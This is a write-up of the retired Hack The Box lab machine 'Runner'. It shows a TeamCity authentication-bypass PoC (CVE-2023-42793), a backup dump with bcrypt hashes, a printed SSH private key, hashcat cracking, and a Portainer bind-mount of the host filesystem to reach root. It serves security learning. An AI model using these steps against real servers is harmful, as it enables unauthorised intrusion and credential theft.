---
name: Runner
difficulty: Medium
os: Linux
thumbnail: https://labs.hackthebox.com/storage/avatars/029d258b4444bc4226b90b1f8f27d086.png
active: false
summary: A TeamCity login bypass gives up a backup full of credentials, and Portainer mounts the host's disk.
---

Runner is a Medium Linux box. A TeamCity server on a hidden subdomain is vulnerable to CVE-2023-42793, which mints an admin token; a backup dump then leaks user hashes and an SSH key for `john`. From there a Portainer instance, reachable with the same cracked password, is abused to bind-mount the host's filesystem into a container and read `root.txt`.

# Enumeration

The main site has little of interest; gobuster only finds an `/assets` path.

Subdomain fuzzing came up empty on my first few wordlists.

Coming back with a different list finally returned one:

```shell
$ ffuf -w /usr/share/seclists/Discovery/DNS/bug-bounty-program-subdomains-trickest-inventory.txt -u http://runner.htb -H "HOST: FUZZ.runner.htb" -fs 154
teamcity
```

# TeamCity

TeamCity is JetBrains' CI/CD server. This one is version `2023.05.3 (build 129390)`, which is vulnerable to `CVE-2023-42793`, an authentication bypass that lets you create an admin access token.

There's a public PoC: [https://github.com/H454NSec/CVE-2023-42793](https://github.com/H454NSec/CVE-2023-42793)

It hands back working admin credentials for the panel:
```shell
$ python3 rce.py -u http://teamcity.runner.htb/   
[+] http://teamcity.runner.htb/login.html [<user>:<pass>]
```

I first tried adding a build step that ran a reverse shell, but a build needs an agent to run on and I couldn't attach one, so that was a dead end.

The admin area has a backup feature instead. Running one produces a dump that includes the database.

The `users` table holds the password hashes:

```csv
ID, USERNAME, PASSWORD, NAME, EMAIL, LAST_LOGIN_TIMESTAMP, ALGORITHM
1, admin, $2a$07$neV5T/BlEDiMQUs.gM1p4uYl8xl8kvNUo4/8Aja2sAWHAQLWqufye, John, john@runner.htb, 1714991978354, BCRYPT
2, matthew, $2a$07$q.m8WQP8niXODv55lJVovOmxGtg6K/YPHbD48/JQsdGLulmeVo.Em, Matthew, matthew@runner.htb, 1709150421438, BCRYPT
11, h454nsec6458, $2a$07$rCKkd6RTVc.MpnOU.Ipk4eAYyBHh/5NKES5CCwtuE4vrb.ZmE.OJC, , "", 1714992251695, BCRYPT
```

Matthew's hash cracks with rockyou:
```shell
$ hashcat -m 3200 -a 0 '$2a$07$q.m8WQP8niXODv55lJVovOmxGtg6K/YPHbD48/JQsdGLulmeVo.Em' /usr/share/wordlists/rockyou.txt.gz
matthew:piper123
```

The backup also contains an SSH private key at `/config/projects/AllProjects/pluginData/ssh_keys/ida_rsa`:

```key
-----BEGIN OPENSSH PRIVATE KEY-----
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
KgK8c9z2ecgZsAAAALam9obkBydW5uZXI=
-----END OPENSSH PRIVATE KEY-----
```

Fix the permissions and derive the public key to see who it belongs to:
```shell
$ chmod 600 john
$ ssh-keygen -y -f john > john.pub
$ cat john.pub

ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQCWTatGGbtPZ2DbPf5jqKhI5WzO82UDjBFLi3LyqsYxIKmdnIQhI+WG0calO7SgYjXUVO6fsfNCPs6t7tgwL5KwwiVLvwwZTaiBvROnZs5jlE3X9f0yIr9ITiWJOeOE9TUWoEh7GZcqWBL+O/ntZS1zkKyBNQZiSlpfpxPaB6I2ocucHlAP5kolYF+UXo/2tO3OQR1xZgq0OnQ+Fy7UVRV5Ak6lvXfD8vQYaLJrZGRmCsjBdHqXdgJf6YFEV+FEUcuZ3+WDL9HYZCkFZQMH2tRL6a0embhzfvzqDXUg9mj7vgjsGE6fUjPYTko7S1baN5/KVjYytiA6OOrl+PQXPd6iPiHG1nK5/QZHwKrUCSjAnIM/TZfMi9VkoIwOBU0AwfkHsI5NfwKNTNzS+4pXmItKL69HHq9hClC/jCWHUfiFSWBpVKKagCqLMk9SrICL2hSEdcZjvXHmAJRd5QtkkxwNgoFnbPN7Hf6I8FiL21OycIhJci9MNvfZ+abWpGYhHJc= john@runner
```

# User john

The comment reads `john@runner`, so SSH in as john with the key:
```shell
$ ssh john@runner.htb -i john.key
```

linpeas turns up another virtual host in `/etc/hosts`:
```shell
╔══════════╣ Hostname, hosts and DNS                                                                                                                           
runner                                                                                                                                                         
127.0.0.1 localhost                                                                                                                                            
127.0.1.1 runner runner.htb teamcity.runner.htb portainer-administration.runner.htb 
```

`portainer-administration.runner.htb` is running Portainer, a Docker management UI.

# Portainer

Matthew's cracked password logs straight into it: [http://portainer-administration.runner.htb/#!/auth](http://portainer-administration.runner.htb/#!/auth)

```
Username: matthew
Password: piper123
```

It's a near-empty install running `Community Edition 2.19.4`.

Two ways out of a container come to mind:

* Run a privileged container and break out to the host.
* Bind-mount the host's filesystem into a container and read it directly.

# Root

Matthew can't create a privileged container, so the first idea is out.

The volume tab does allow a custom driver with options, though. These aren't documented well and the errors are useless, so it took a while to land on the right combination.

These map the host's root into the volume:
* `Name:` device `Value:` /
* `Name:` type     `Value:` none
* `Name:` o          `Value:` bind

Create a container from the Ubuntu image that's already present (`sha256:ca2b0f26964cf2e80ba3e084d5983dab293fdb87485dc6445f3f7bbfc89d7459`).

Mount the new volume at `/mnt/host`, open a console into the container, and `root.txt` is readable:

```shell
$ cat /mnt/host/root/root.txt
xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx
```
